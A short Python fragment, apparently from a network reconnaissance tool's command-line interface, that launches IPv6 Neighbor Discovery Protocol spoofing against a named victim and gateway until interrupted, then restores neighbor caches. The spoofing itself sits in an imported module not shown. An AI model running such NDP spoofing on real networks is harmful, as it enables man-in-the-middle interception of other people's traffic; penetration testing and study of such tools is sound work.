    require_root()
    from netrecon.modules.ndp_spoofer import NDPSpoofer

    spoofer = NDPSpoofer(
        victim_ipv6=target,
        gateway_ipv6=gateway,
        interface=interface,
        interval=interval,
        on_event=lambda msg: console.print(f"  [dim]{msg}[/dim]"),
    )
    try:
        spoofer.start()
        print_info("NDP spoofing active. Press Ctrl+C to stop and restore neighbor caches.")
        while spoofer.is_running():
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        spoofer.stop()
        print_success(f"Stopped. Sent {spoofer.packets_sent} NDP packet(s).")
